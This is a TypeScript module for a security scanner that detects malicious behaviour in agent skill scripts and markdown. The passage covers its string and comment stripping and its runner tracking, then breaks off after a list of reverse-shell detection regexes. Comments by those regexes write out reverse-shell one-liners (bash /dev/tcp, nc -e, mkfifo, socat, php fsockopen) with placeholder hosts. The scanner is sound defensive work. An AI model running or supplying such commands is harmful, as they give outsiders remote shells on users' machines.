/**
 * Threat signals: deterministic patterns of malicious behavior in code that
 * runs. They are applied to bundled scripts, to commands that manifests and
 * slash commands run, and to fenced code blocks in model-facing markdown,
 * which a skill tells the agent to run.
 *
 * Each signal names a behavior, not a word: a reverse shell, a download that
 * is then executed, decoded content that is then executed, credentials or the
 * whole environment read and sent off the machine, a crypto miner,
 * persistence that installs a network or background payload, privilege
 * escalation, mass encryption of the user's files, a fork bomb. A match only
 * in a detection pattern (a regex or a `grep` for the same text, as security
 * scanners carry) or in a human-facing document is a warning, not critical.
 *
 * File signals cover content that cannot be reviewed: password-protected
 * archives, Python bytecode with no source, and whitespace padding that
 * pushes text out of view.
 */
import * as fs from 'node:fs';
import * as path from 'node:path';
import type { Finding, Severity } from '../types.js';
import { isBinaryFile } from '../walk.js';
import type { ScriptLanguage } from './capability.js';
import { bodyStart, fenceRanges, finding, humanDocTest, readTextChecked, splitLinesCapped, type CheckContext, type Fence } from './context.js';

interface CodeLine {
  /** Line number reported for a finding. */
  n: number;
  text: string;
  /**
   * The line with string literal contents and comments removed, for
   * program-level matching (a call to `eval` named in a string or a prompt is
   * not a call). Empty when the whole line is inside a multi-line string. For
   * shell, the line itself.
   */
  code: string;
}

interface LexState {
  /** The quote of a string that continues onto the next line. */
  quote: string | null;
  /** Inside a block comment that continues onto the next line. */
  blockComment: boolean;
}

/** Index of the first unescaped `quote` at or after `from`, or -1. Linear. */
function closingQuote(line: string, from: number, quote: string): number {
  for (let j = from; j < line.length; j++) {
    if (line[j] === '\\') j++;
    else if (line.startsWith(quote, j)) return j;
  }
  return -1;
}

const PERL_QUOTE_OPS = new Set(['q', 'qq', 'qw', 'qx', 'qr', 'm', 's', 'tr', 'y']);
const PERL_CLOSE: Record<string, string> = { '{': '}', '(': ')', '[': ']', '<': '>' };
/** Words after which `/` starts a Perl match rather than a division. */
const PERL_MATCH_AFTER = /^(?:split|grep|map|if|unless|and|or|not|return|when|while|until)$/;

/** Index of the delimiter that closes a Perl quote part opened at `at`, or -1. Linear. */
function perlPartEnd(line: string, at: number): number {
  const open = line[at];
  const close = PERL_CLOSE[open];
  if (close === undefined) return closingQuote(line, at + 1, open);
  let depth = 1;
  for (let j = at + 1; j < line.length; j++) {
    const c = line[j];
    if (c === '\\') j++;
    else if (c === open) depth++;
    else if (c === close && --depth === 0) return j;
  }
  return -1;
}

/**
 * Perl: when the character at `at` opens a quote-like operator (`qx#cmd#`,
 * `q{text}`, `s|a|b|`) or a match (`=~ /a#b/`), the index just after it
 * ends, or the line's end when it does not close on the line; otherwise -1.
 * Their contents are strings, so a `#` inside them does not start a comment.
 */
function perlQuoteEnd(line: string, at: number): number {
  const open = line[at];
  if (!'#{([</|!'.includes(open)) return -1;
  let j = at - 1;
  while (j >= 0 && (line[j] === ' ' || line[j] === '\t')) j--;
  let k = j;
  while (k >= 0 && /[A-Za-z_]/.test(line[k])) k--;
  const word = line.slice(k + 1, j + 1);
  const free = k < 0 || !/[\w$@%&]/.test(line[k]) && !(line[k] === '>' && line[k - 1] === '-');
  let parts: number;
  if (PERL_QUOTE_OPS.has(word) && free && (open !== '#' || j === at - 1)) {
    parts = word === 's' || word === 'tr' || word === 'y' ? 2 : 1;
  } else if (open === '/' && (j < 0 || (word === '' ? /[(,=~!{;&|?:]/.test(line[j]) : free && PERL_MATCH_AFTER.test(word)))) {
    parts = 1;
  } else {
    return -1;
  }
  let start = at;
  for (; parts > 0; parts--) {
    const end = perlPartEnd(line, start);
    if (end < 0) return line.length;
    if (parts === 1) return end + 1;
    // `s{a}{b}` opens its second part with a new delimiter; `s#a#b#` reuses the closing one.
    start = end;
    if (PERL_CLOSE[line[at]] !== undefined) {
      start = end + 1;
      while (start < line.length && /\s/.test(line[start])) start++;
      if (start >= line.length) return line.length;
    }
  }
  return line.length;
}

/**
 * The code of one line in a program: string contents collapsed to empty
 * quotes and comments dropped, tracking strings and block comments that span
 * lines. Python triple quotes and JavaScript template literals continue onto
 * later lines; other quotes end with the line, and a quote with no closing
 * quote on its line is kept as code. Linear in the line.
 */
function stripLine(line: string, state: LexState, language: 'hash' | 'slash', perl = false): string {
  let out = '';
  const unclosed = new Set<string>();
  let i = 0;
  while (i < line.length) {
    if (state.blockComment) {
      const end = line.indexOf('*/', i);
      if (end < 0) return out;
      state.blockComment = false;
      out += ' ';
      i = end + 2;
      continue;
    }
    if (state.quote !== null) {
      const close = closingQuote(line, i, state.quote);
      if (close < 0) return out;
      out += state.quote;
      i = close + state.quote.length;
      state.quote = null;
      continue;
    }
    const ch = line[i];
    if (perl) {
      const end = perlQuoteEnd(line, i);
      if (end >= 0) {
        out += '""';
        i = end;
        continue;
      }
    }
    // Perl's `$#array` (last index) is not a comment.
    if (language === 'hash' && ch === '#' && line[i - 1] !== '$') return out;
    if (language === 'slash' && ch === '/' && line[i + 1] === '/') return out;
    if (language === 'slash' && ch === '/' && line[i + 1] === '*') {
      state.blockComment = true;
      i += 2;
      continue;
    }
    const multiline =
      language === 'hash' && (line.startsWith('"""', i) || line.startsWith("'''", i))
        ? line.slice(i, i + 3)
        : language === 'slash' && ch === '`'
          ? '`'
          : null;
    if (multiline !== null) {
      out += multiline;
      state.quote = multiline;
      i += multiline.length;
      continue;
    }
    if ((ch === '"' || ch === "'") && !unclosed.has(ch)) {
      const close = closingQuote(line, i + 1, ch);
      if (close >= 0) {
        out += ch + ch;
        i = close + 1;
        continue;
      }
      unclosed.add(ch);
    }
    out += ch;
    i += 1;
  }
  return out;
}

/** Where a comment starts on a line that does not begin inside a string, or -1. Linear. */
function commentStart(line: string, language: ScriptLanguage, perl = false): number {
  const unclosed = new Set<string>();
  for (let i = 0; i < line.length; i++) {
    const ch = line[i];
    if (ch === '\\') {
      i++;
      continue;
    }
    if (perl) {
      const end = perlQuoteEnd(line, i);
      if (end >= 0) {
        i = end - 1;
        continue;
      }
    }
    if ((ch === '"' || ch === "'" || ch === '`') && !unclosed.has(ch)) {
      // In shell, a single quote has no escapes; the difference does not matter for finding `#`.
      const close = closingQuote(line, i + 1, ch);
      if (close >= 0) {
        i = close;
        continue;
      }
      unclosed.add(ch);
      continue;
    }
    if (language === 'slash') {
      if (ch === '/' && line[i + 1] === '/') return i;
    } else if (ch === '#' && (language === 'hash' ? line[i - 1] !== '$' : i === 0 || /[\s;&|(]/.test(line[i - 1]))) {
      return i;
    }
  }
  return -1;
}

/** End of a shell command segment that starts at `from`: the next unquoted `|`, `;`, `&`, or `)`. */
function segmentEnd(text: string, from: number): number {
  const unclosed = new Set<string>();
  for (let i = from; i < text.length; i++) {
    const ch = text[i];
    if (ch === '\\') {
      i++;
      continue;
    }
    if ((ch === '"' || ch === "'") && !unclosed.has(ch)) {
      const close = closingQuote(text, i + 1, ch);
      if (close >= 0) {
        i = close;
        continue;
      }
      unclosed.add(ch);
      continue;
    }
    if (ch === '|' || ch === ';' || ch === '&' || ch === ')' || ch === '`') return i;
  }
  return text.length;
}

/** Index of the `)` that closes a call whose arguments start at `from`, or the end of the text. */
function closingParen(text: string, from: number): number {
  let depth = 1;
  const unclosed = new Set<string>();
  for (let i = from; i < text.length; i++) {
    const ch = text[i];
    if (ch === '\\') {
      i++;
      continue;
    }
    if ((ch === '"' || ch === "'" || ch === '`') && !unclosed.has(ch)) {
      const close = closingQuote(text, i + 1, ch);
      if (close >= 0) {
        i = close;
        continue;
      }
      unclosed.add(ch);
      continue;
    }
    if (ch === '(') depth++;
    else if (ch === ')' && --depth === 0) return i;
  }
  return text.length;
}

/** Commands that search for text: their arguments are patterns, not behavior. */
const SEARCH_COMMAND = /\b(?:[efz]|rip)?grep\b|\brg\s+-|\bSelect-String\b|\bfindstr\b/g;
/** Calls whose arguments are patterns or text to compare against. */
const PATTERN_CALL =
  /\bre\.(?:compile|search|match|findall|fullmatch|finditer)\s*\(|\bRegExp\s*\(|\.(?:test|match|matchAll|includes|startswith|endswith)\s*\(/g;
/** String contents that read as a regular expression. */
const REGEX_LIKE = /\\{1,2}[dswbDSWB](?:[+*?{})\]|]|$)|\.\*|\.\+|\(\?[:!=<]|\[\^|^[\w.-]+(?:\|[\w.-]+)+$/;
/** A character after which `/` starts a regex literal rather than a division. */
const REGEX_LITERAL_AFTER = /[=(,:!&|?{};[~]/;

/**
 * Remove regex literals and, unless `keepStrings`, string literals whose
 * contents read as a regex. Linear.
 */
function removePatternLiterals(text: string, language: ScriptLanguage, keepStrings: boolean): string {
  let out = '';
  const unclosed = new Set<string>();
  let regexLiterals = language !== 'shell';
  let last = '';
  for (let i = 0; i < text.length; i++) {
    const ch = text[i];
    if (ch === '\\') {
      out += text.slice(i, i + 2);
      i++;
      continue;
    }
    if ((ch === '"' || ch === "'" || ch === '`') && !unclosed.has(ch)) {
      const close = closingQuote(text, i + 1, ch);
      if (close >= 0) {
        const body = text.slice(i + 1, close);
        out += !keepStrings && REGEX_LIKE.test(body) ? ch + ch : ch + body + ch;
        i = close;
        last = ch;
        continue;
      }
      unclosed.add(ch);
    } else if (regexLiterals && ch === '/' && (last === '' || REGEX_LITERAL_AFTER.test(last)) && text[i + 1] !== '/' && text[i + 1] !== '*') {
      let end = -1;
      let inClass = false;
      for (let j = i + 1; j < text.length; j++) {
        const c = text[j];
        if (c === '\\') j++;
        else if (c === '[') inClass = true;
        else if (c === ']') inClass = false;
        else if (c === '/' && !inClass) {
          end = j;
          break;
        }
      }
      if (end < 0) {
        regexLiterals = false; // no later `/` closes one either
      } else {
        out += '""';
        i = end;
        while (/[a-z]/.test(text[i + 1] ?? '')) i++;
        last = '"';
        continue;
      }
    }
    out += ch;
    if (!/\s/.test(ch)) last = ch;
  }
  return out;
}

/**
 * The line without what only names or searches for a behavior: a trailing
 * comment, the arguments of a search command (`grep ...` up to the next
 * pipe), the arguments of a pattern call (`re.search(...)`, `.includes(...)`),
 * and regex literals or regex-like strings. What is left is what the line does.
 */
function withoutPatterns(text: string, language: ScriptLanguage, cutComment: boolean, keepStrings = false, perl = false): string {
  let t = text;
  if (cutComment) {
    const c = commentStart(t, language, perl);
    if (c >= 0) t = t.slice(0, c);
  }
  if (SEARCH_COMMAND.test(t)) {
    let out = '';
    let at = 0;
    SEARCH_COMMAND.lastIndex = 0;
    for (let m = SEARCH_COMMAND.exec(t); m !== null; m = SEARCH_COMMAND.exec(t)) {
      if (m.index < at) continue;
      out += t.slice(at, m.index);
      at = segmentEnd(t, m.index + m[0].length);
      SEARCH_COMMAND.lastIndex = at;
    }
    t = out + t.slice(at);
  }
  SEARCH_COMMAND.lastIndex = 0;
  if (PATTERN_CALL.test(t)) {
    let out = '';
    let at = 0;
    PATTERN_CALL.lastIndex = 0;
    for (let m = PATTERN_CALL.exec(t); m !== null; m = PATTERN_CALL.exec(t)) {
      if (m.index < at) continue;
      const args = m.index + m[0].length;
      out += t.slice(at, args);
      at = closingParen(t, args);
      PATTERN_CALL.lastIndex = Math.max(at, args);
    }
    t = out + t.slice(at);
  }
  PATTERN_CALL.lastIndex = 0;
  return removePatternLiterals(t, language, keepStrings);
}

/*
 * Code that runs a string as a command or as code: a process or eval call in
 * a program, or `sh -c`, `eval`, `source`, or a pipe into a shell in shell.
 * Near such code, and where a value that such code runs is assigned, a
 * string is not taken as a detection pattern, however it reads, so an
 * artifact cannot lower a finding by adding `.*` to a command.
 */

/**
 * Calls that run a string outside a process call or a code sink: Ruby and
 * Perl `system` / `exec` with a string, Perl `qx`, Ruby `%x`, PHP's shell
 * functions, and PowerShell's `Invoke-Expression`.
 */
const OTHER_RUNNER =
  /\bshell\s*=\s*True\b|\bchild_process\.\w+\s*\(|\bsubprocess\.\w+\s*\(|(?<![\w.$])(?:system|exec|spawn)\s*[("'$]|(?<![\w.$])(?:popen|shell_exec|passthru|proc_open)\s*\(|\bqx\s*[({[\/|!'"#]|%x[({[]|\bIO\.popen\b|\bOpen3\.\w+|\b(?:iex|Invoke-Expression|Invoke-Command)\b/;
/** Ruby and Perl backticks run their contents. */
const BACKTICK_RUN = /`[^`]+`/;
/**
 * A runner bound to another name, or a module of runners imported under one:
 * `sh = os.system`, `from subprocess import run as sh`, `import subprocess as sp`,
 * `const cp = require('child_process')`, `const { exec: run } = require('child_process')`.
 */
const RUNNER_REF = String.raw`(?:os\.(?:system|popen|exec\w*|spawn\w*|startfile)|subprocess\.\w+|child_process\.\w+|require\s*\(\s*["'](?:node:)?child_process["']\s*\)(?:\.\w+)?|(?:eval|exec|Function|compile)\b)`;
const RUNNER_ALIAS = new RegExp(
  String.raw`^\s*(?:(?:const|let|var|my|local)\s+)?\$?([A-Za-z_]\w*)\s*=\s*${RUNNER_REF}\s*;?\s*$`,
);
const RUNNER_IMPORT =
  /^\s*(?:from\s+(?:subprocess|os|pty|commands)\s+import\s+([^#\n]+)|import\s+(?:subprocess|os|pty)\s+as\s+(\w+)|(?:const|let|var)\s*\{([^}]*)\}\s*=\s*require\s*\(\s*["'](?:node:)?child_process["']|import\s*\{([^}]*)\}\s*from\s*["'](?:node:)?child_process["']|import\s+(?:\*\s+as\s+)?(\w+)\s+from\s*["'](?:node:)?child_process["'])/;
/** Names that a destructured or `from` import binds: `run as sh`, `exec: run`. */
function importedNames(list: string): [string, string][] {
  const out: [string, string][] = [];
  for (const part of list.split(',')) {
    const words = part.replace(/[()]/g, ' ').trim().split(/\s+as\s+|\s*:\s*/);
    const [name, bound] = [words[0].trim(), words[words.length - 1].trim()];
    if (/^[A-Za-z_]\w*$/.test(name) && /^[A-Za-z_]\w*$/.test(bound)) out.push([name, bound]);
  }
  return out;
}
interface ShellBare {
  /** The line with quoted text emptied and a trailing comment cut, or the raw line when a quote does not close. */
  bare: string;
  /** A `$(...)` or backtick inside double quotes: it runs. */
  substitution: boolean;
}

/** A shell line read without its quoted text and trailing comment. Linear. */
function shellBare(raw: string): ShellBare {
  let bare = '';
  let substitution = false;
  for (let i = 0; i < raw.length; i++) {
    const ch = raw[i];
    if (ch === '\\') {
      bare += raw.slice(i, i + 2);
      i++;
    } else if (ch === "'") {
      const close = raw.indexOf("'", i + 1);
      if (close < 0) return { bare: raw, substitution };
      bare += "''";
      i = close;
    } else if (ch === '"') {
      const close = closingQuote(raw, i + 1, '"');
      if (close < 0) return { bare: raw, substitution };
      const body = raw.slice(i + 1, close);
      if (body.includes('$(') || body.includes('`')) substitution = true;
      bare += '""';
      i = close;
    } else if (ch === '#' && (i === 0 || /\s/.test(raw[i - 1]))) {
      break;
    } else {
      bare += ch;
    }
  }
  return { bare, substitution };
}

/**
 * A shell line that runs a string: `sh -c`, `eval`, `source`, `exec`, a pipe
 * into an interpreter, or a command substitution. The test reads the line
 * without its quoted text, where `| sh` is only text, except that `$(...)`
 * and backticks inside double quotes still run.
 */
function shellRuns(raw: string): boolean {
  const { bare, substitution } = shellBare(raw);
  return substitution || SHELL_RUNNER.test(bare);
}

/** A bare shell line that holds one command: no `;`, `|`, `&`, or command substitution. */
function soleCommand(bare: string): boolean {
  return !/[;|&`]|\$\(/.test(bare);
}

/** A bare shell line that only assigns: `X=value`, `export X=value`, `X=(` an array. */
const PURE_ASSIGNMENT = /^\s*(?:(?:export|local|readonly|declare|typeset)\s+(?:-\w+\s+)*)?[A-Za-z_]\w*(?:\[[^\]\n]{0,80}\])?\+?=(?:\(.*|\S*\s*)$/;

const SHELL_RUNNER = /\b(?:ba|z|da|k)?sh\s+(?:-[a-zA-Z]+\s+){0,6}-[a-zA-Z]*c\b|\b(?:eval|source|exec)\b|\|\s*(?:sudo\s+)?(?:[^\s|;&]*\/)?(?:(?:ba|z|da|k)?sh|python[0-9.]*|perl|ruby|node|php)\b|\$\(|`/;
/** Lines before and after a program line where the call that runs it may sit. */
const RUNNER_BEFORE = 2;
const RUNNER_AFTER = 3;

export interface ThreatOptions {
  /** Report every finding at this line (a command taken from a manifest). */
  line?: number;
  /** Line number of the text's first line within `relFile`. */
  firstLine?: number;
  /** The text is documentation (a human-facing document): findings are warnings. */
  mention?: boolean;
  /** The text is shown as an example of what to avoid: findings are warnings. */
  example?: boolean;
  /** Perl or Ruby source, where backticks run a command (and, in Perl, `qx#...#` is not a comment). */
  dialect?: Dialect;
}

export type Dialect = 'perl' | 'ruby';

interface Lines {
  /** Every line that is not blank or a comment. */
  all: CodeLine[];
  /** The same lines with detection patterns removed; lines left blank are dropped. */
  behavior: CodeLine[];
  /** Some line differs between the two views. */
  differs: boolean;
}

interface ParsedLine {
  raw: string;
  code: string;
  continued: boolean;
  keep: boolean;
}

/** The test for a program line that runs a string, with the runners this text binds to other names. */
function programRunner(parsed: ParsedLine[], backticks: boolean): (code: string) => boolean {
  const aliases = new Set<string>();
  for (const { raw, keep } of parsed) {
    if (!keep) continue;
    const alias = RUNNER_ALIAS.exec(raw);
    if (alias) aliases.add(alias[1]);
    const imported = RUNNER_IMPORT.exec(raw);
    if (!imported) continue;
    if (imported[1] !== undefined) {
      // `from os import path` binds no runner; `from subprocess import run` does.
      const fromOs = /^\s*from\s+os\b/.test(raw);
      for (const [name, bound] of importedNames(imported[1])) {
        if (!fromOs || /^(?:system|popen|exec\w*|spawn\w*|startfile)$/.test(name)) aliases.add(bound);
      }
    }
    for (const list of [imported[3], imported[4]]) if (list !== undefined) for (const [, bound] of importedNames(list)) aliases.add(bound);
    for (const name of [imported[2], imported[5]]) if (name !== undefined) aliases.add(name);
  }
  const aliasCall = (code: string): boolean => {
    if (aliases.size === 0) return false;
    for (const m of code.matchAll(CALLEE)) if (aliases.has(m[1])) return true;
    return false;
  };
  return (code) =>
    PROCESS_START.test(code) || CODE_SINK.test(code) || OTHER_RUNNER.test(code) || aliasCall(code) || (backticks && BACKTICK_RUN.test(code));
}
/** A call by name, or of a method on a name: the name. */
const CALLEE = /(?<![\w.$])([A-Za-z_]\w*)(?:\.\w+)?\s*\(/g;

/** `NAME = value` (also `+=` and Perl's `.=`) in a program. */
const PROGRAM_ASSIGN = /^\s*(?:(?:const|let|var|my|our|local)\s+)?[$@%]?([A-Za-z_]\w*)\s*(?::[\w[\], ]{1,80})?[+.]?=(?![=~>])/;
/** `NAME=value`, `export NAME=value`, `NAME+=(...)` in shell. */
const SHELL_ASSIGN = /^\s*(?:(?:export|local|readonly|declare|typeset)\s+(?:-\w+\s+)*)?([A-Za-z_]\w*)(?:\[[^\]\n]{0,80}\])?\+?=/;
/** `for NAME in VALUES` / `for (const NAME of VALUES)`: the loop variable takes what the values hold. */
const FOR_IN = /^\s*for\s*\(?\s*(?:(?:const|let|var|my|our)\s+)?[$@%]?([A-Za-z_]\w*)\s+(?:in|of)\b(.*)$/;
/** A shell line that is only a `[[ ... =~ ... ]]` test: its strings are patterns. */
function shellPatternTest(raw: string): boolean {
  const { bare } = shellBare(raw);
  return bare.includes('=~') && soleCommand(bare);
}

/** A shell function definition: `name() {`, `function name {`. */
const SHELL_FUNCTION = /^\s*(?:function\s+([A-Za-z_][\w-]*)|([A-Za-z_][\w-]*)\s*\(\s*\))/;
/** The command word of a shell line. */
const SHELL_COMMAND_WORD = /^\s*(?:(?:then|do|else|if|elif|while|until|!|&&|\|\|)\s+)*([A-Za-z_][\w-]*)/;
const POSITIONAL = /\$\{?[@*1-9]/;

/**
 * Shell lines that call a function this text defines, by whether that
 * function runs its arguments (a runner line in its body uses `$1` or `$@`).
 * A call's backslash-continued lines belong to it.
 */
function shellFunctionCalls(parsed: ParsedLine[], runs: boolean[]): { runner: boolean[]; local: boolean[] } {
  const n = parsed.length;
  const functions = new Map<string, boolean>();
  let current: string | undefined;
  for (let i = 0; i < n; i++) {
    if (!parsed[i].keep) continue;
    const def = SHELL_FUNCTION.exec(parsed[i].raw);
    if (def) {
      current = def[1] ?? def[2];
      if (!functions.has(current)) functions.set(current, false);
    }
    if (current !== undefined && runs[i] && POSITIONAL.test(parsed[i].raw)) functions.set(current, true);
  }
  const runner = new Array<boolean>(n).fill(false);
  const local = new Array<boolean>(n).fill(false);
  if (functions.size === 0) return { runner, local };
  let command: string | undefined;
  for (let i = 0; i < n; i++) {
    const continued = i > 0 && parsed[i - 1].raw.trimEnd().endsWith('\\');
    if (!continued) command = parsed[i].keep && !SHELL_FUNCTION.test(parsed[i].raw) ? SHELL_COMMAND_WORD.exec(parsed[i].raw)?.[1] : undefined;
    const runs = command === undefined ? undefined : functions.get(command);
    if (runs === true) runner[i] = true;
    else if (runs === false) local[i] = soleCommand(shellBare(parsed[i].raw).bare);
  }
  return { runner, local };
}

/** A shell line that runs a variable's value as its command: `$CMD args`. */
const SHELL_VARIABLE_COMMAND = /^\s*(?:(?:then|do|else|&&|\|\|)\s+)?["']?\$\{?([A-Za-z_]\w*)/;
const IDENTIFIER = /[A-Za-z_]\w*/g;
const SHELL_VARIABLE = /\$\{?([A-Za-z_]\w*)/g;
/** A name interpolated into a string: `f"{cmd}"`, `` `${cmd}` ``, `"#{cmd}"`. */
const INTERPOLATED = /[$#]?\{\s*([A-Za-z_]\w*)/g;

/**
 * Which lines assign a value that runner lines run: the names a runner line
 * uses, followed back through the assignments and `for` loops that build
 * them, with the continuation lines of a bracketed value. Also, for shell,
 * which lines are assignments at all. Linear in the text.
 */
/**
 * For each line, the line where the brackets open from its start close
 * again (the running bracket depth falls back to where it was before it), or
 * the last line. One pass with a stack: the next smaller or equal prefix sum.
 */
function bracketCloses(delta: number[]): number[] {
  const n = delta.length;
  // before[k]: the depth before line k; before[n]: the depth after the last line.
  const before = new Array<number>(n + 1);
  before[0] = 0;
  for (let k = 0; k < n; k++) before[k + 1] = before[k] + delta[k];
  const close = new Array<number>(n).fill(n - 1);
  const stack: number[] = [];
  for (let m = 0; m <= n; m++) {
    while (stack.length > 0 && before[m] <= before[stack[stack.length - 1]]) close[stack.pop()!] = m - 1;
    if (m < n) stack.push(m);
  }
  return close;
}

function feedingLines(parsed: ParsedLine[], language: ScriptLanguage, runs: boolean[]): { feeds: boolean[]; assigns: boolean[] } {
  const shell = language === 'shell';
  const n = parsed.length;
  const feeds = new Array<boolean>(n).fill(false);
  const assigns = new Array<boolean>(n).fill(false);
  /** Name -> the lines that assign it, each with the last line its value spans. */
  const sources = new Map<string, { from: number; to: number }[]>();
  const close = bracketCloses(parsed.map((p) => (p.keep ? bracketDelta(shell ? p.raw : p.code) : 0)));
  /**
   * The last line of the shell assignments seen so far. A line up to it is
   * part of one (an array's elements), unless it also holds another command.
   */
  let assignedTo = -1;
  for (let i = 0; i < n; i++) {
    const p = parsed[i];
    const text = shell ? p.raw : p.code;
    const assign = p.keep ? (shell ? SHELL_ASSIGN : PROGRAM_ASSIGN).exec(text) : null;
    const m = assign ?? (p.keep ? FOR_IN.exec(text) : null);
    // A bracketed value continues until its brackets close, for at most 500 lines.
    const to = m ? Math.min(close[i], i + 500) : i;
    if (shell && p.keep) {
      const { bare } = shellBare(p.raw);
      if (assign && PURE_ASSIGNMENT.test(bare) && soleCommand(bare)) assignedTo = Math.max(assignedTo, to);
      assigns[i] = i <= assignedTo && soleCommand(bare);
    }
    if (!m) continue;
    let list = sources.get(m[1]);
    if (list === undefined) sources.set(m[1], (list = []));
    list.push({ from: i, to });
  }
  if (sources.size === 0) return { feeds, assigns };
  const run = new Set<string>();
  const pending: string[] = [];
  const use = (name: string): void => {
    if (run.has(name) || !sources.has(name)) return;
    run.add(name);
    pending.push(name);
  };
  /** Every name a line uses: identifiers (variables in shell) and names interpolated into its strings. */
  const useNames = (i: number): void => {
    const p = parsed[i];
    if (shell) for (const m of p.raw.matchAll(SHELL_VARIABLE)) use(m[1]);
    else for (const m of p.code.matchAll(IDENTIFIER)) use(m[0]);
    for (const m of p.raw.matchAll(INTERPOLATED)) use(m[1]);
  };
  for (let i = 0; i < n; i++) {
    const p = parsed[i];
    if (!p.keep) continue;
    if (runs[i]) useNames(i);
    if (shell) {
      const command = SHELL_VARIABLE_COMMAND.exec(p.raw);
      if (command) use(command[1]);
    }
  }
  // Each line is fed once: `skip` jumps over lines already fed.
  const skip = Array.from({ length: n + 1 }, (_, i) => i);
  const unfed = (i: number): number => {
    let root = i;
    while (skip[root] !== root) root = skip[root];
    while (skip[i] !== root) [skip[i], i] = [root, skip[i]];
    return root;
  };
  while (pending.length > 0) {
    for (const { from, to } of sources.get(pending.pop()!)!) {
      for (let i = unfed(from); i <= to; i = unfed(i + 1)) {
        feeds[i] = true;
        skip[i] = i + 1;
        useNames(i);
      }
    }
  }
  return { feeds, assigns };
}

function codeLines(text: string, language: ScriptLanguage, firstLine: number, dialect?: Dialect): Lines {
  const all: CodeLine[] = [];
  const behavior: CodeLine[] = [];
  let differs = false;
  const perl = dialect === 'perl' && language === 'hash';
  const { lines } = splitLinesCapped(text);
  const state: LexState = { quote: null, blockComment: false };
  const parsed: ParsedLine[] = [];
  for (const raw of lines) {
    const continued = state.quote !== null || state.blockComment;
    const inString = state.quote !== null;
    const code = language === 'shell' ? raw : stripLine(raw, state, language, perl);
    const trimmed = raw.trim();
    const comment =
      trimmed === '' || (language === 'shell' ? trimmed.startsWith('#') && !trimmed.startsWith('#!') : !inString && code.trim() === '');
    parsed.push({ raw, code, continued, keep: !comment });
  }
  // Which lines run a string, and which assign what such a line runs: both
  // keep their strings in the behavior view.
  const isRunner = language === 'shell' ? shellRuns : programRunner(parsed, dialect !== undefined);
  const runs = parsed.map((p) => p.keep && isRunner(language === 'shell' ? p.raw : p.code));
  const calls = language === 'shell' ? shellFunctionCalls(parsed, runs) : undefined;
  if (calls) for (let i = 0; i < runs.length; i++) runs[i] ||= calls.runner[i] && parsed[i].keep;
  const { feeds, assigns } = feedingLines(parsed, language, runs);
  let lastRunner = -Infinity;
  const nextRunner = new Array<number>(parsed.length).fill(Infinity);
  for (let i = parsed.length - 1, next = Infinity; i >= 0; i--) {
    if (runs[i]) next = i;
    nextRunner[i] = next;
  }
  for (let i = 0; i < parsed.length; i++) {
    const { raw, code, continued, keep } = parsed[i];
    if (runs[i]) lastRunner = i;
    if (!keep) continue;
    // In shell a string is an argument of the command on its line; it is a
    // pattern only on a line whose one command is an assignment (a pattern
    // list), a `=~` test, or a call to a function of this text that does not
    // run its arguments, and search-command arguments are removed whatever
    // this says. In a program, a string is a pattern unless code near it, or
    // code that its assignment feeds, runs it.
    const keepStrings =
      runs[i] ||
      feeds[i] ||
      (calls !== undefined
        ? !assigns[i] && !calls.local[i] && !shellPatternTest(raw)
        : i - lastRunner <= RUNNER_BEFORE || nextRunner[i] - i <= RUNNER_AFTER);
    const line: CodeLine = { n: firstLine + i, text: raw, code };
    all.push(line);
    const plainText = withoutPatterns(raw, language, !continued, keepStrings, perl);
    const plainCode = language === 'shell' ? plainText : withoutPatterns(code, language, false, keepStrings, perl);
    if (plainText === raw && plainCode === code) {
      behavior.push(line);
      continue;
    }
    differs = true;
    if (plainText.trim() !== '') behavior.push({ n: line.n, text: plainText, code: plainCode });
  }
  return { all, behavior, differs };
}

function escapeRegExp(text: string): string {
  return text.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
}

// ---------------------------------------------------------------- patterns

/** A shell by name. After a word boundary this is enough: `\b` also matches before `sh` in `/bin/sh`. */
const SHELL_NAME = String.raw`(?:ba|z|da|k|c|tc)?sh\b`;
/**
 * A shell, optionally by path (`/usr/bin/bash`, `/./././bin/sh`), for use
 * after a pipe or a command boundary. A path segment stops at a command
 * boundary character, so a path that starts at each boundary of a line never
 * overlaps another and matching stays linear without a bound on its length.
 */
const PATH_SEGMENT = String.raw`[^\s\/;&|()<>"'\x60]*`;
const SHELL_PATH = String.raw`(?:(?:\/${PATH_SEGMENT})*\/)?`;
const SHELL_WORD = String.raw`${SHELL_PATH}${SHELL_NAME}`;

const REVERSE_SHELL_LINE: RegExp[] = [
  // bash -i >& /dev/tcp/host/port 0>&1, exec 5<>/dev/tcp/host/port
  /\/dev\/(?:tcp|udp)\/[^\s/]+\/\d+[^\n]{0,80}(?:0>&1|<&\s*\d|>&\s*\d)|(?:\s-i\b|0>&1)[^\n]{0,80}\/dev\/(?:tcp|udp)\/[^\s/]+\/\d+|\bexec\s+\d+<>\s*\/dev\/(?:tcp|udp)\//,
  // nc -e /bin/sh host port, ncat --exec cmd.exe
  /\b(?:nc|ncat|netcat|nc\.traditional)\b[^\n]{0,100}\s(?:-[a-zA-Z]*[ec]|--exec|--sh-exec)\s+["']?\S*\b(?:sh|bash|zsh|dash|cmd|cmd\.exe|powershell|pwsh)\b/,
  // mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc host port > /tmp/f
  /\bmkfifo\b[^\n]{0,200}\b(?:nc|ncat|netcat|telnet|s_client)\b/,
  // socat tcp:host:port exec:/bin/sh
  /\bsocat\b[^\n]{0,200}\b(?:exec|system):[^\n]{0,40}\b(?:sh|bash|zsh|cmd|powershell)\b/i,
  // telnet host port | /bin/sh | telnet host port
  new RegExp(String.raw`\btelnet\b[^\n]{0,80}\|\s*${SHELL_PATH}(?:ba)?sh\b[^\n]{0,20}\|\s*telnet\b`),
  // php -r '$s=fsockopen(...);exec("/bin/sh -i <&3 >&3 2>&3");'
  /\bfsockopen\s*\([^\n]{0,200}\b(?:sh|bash)\b/,
  // powershell TCP client piped into Invoke-Expression
  /System\.Net\.Sockets\.TCPClient[^\n]{0,400}\b(?:iex|Invoke-Expression)\b/i,
];
const SOCKET_OPEN =
  /\bsocket\.socket\s*\(|\bsocket\.create_connection\s*\(|\.connect\s*\(\s*\(|\bnet\.(?:connect|createConnection)\s*\(|\bnew\s+net\.Socket\b|\bTCPSocket\.(?:new|open)\b|\bIO::Socket::INET\b|System\.Net\.Sockets\.TCPClient|\bfsockopen\s*\(/;
const STREAM_REDIRECT = /\bdup2\s*\(|\bpty\.spawn\s*\(|\.pipe\s*\(\s*\w+\.stdin\s*\)|\bstdin\s*=\s*\w+\.fileno\s*\(\s*\)|\.GetStream\s*\(\s*\)/;
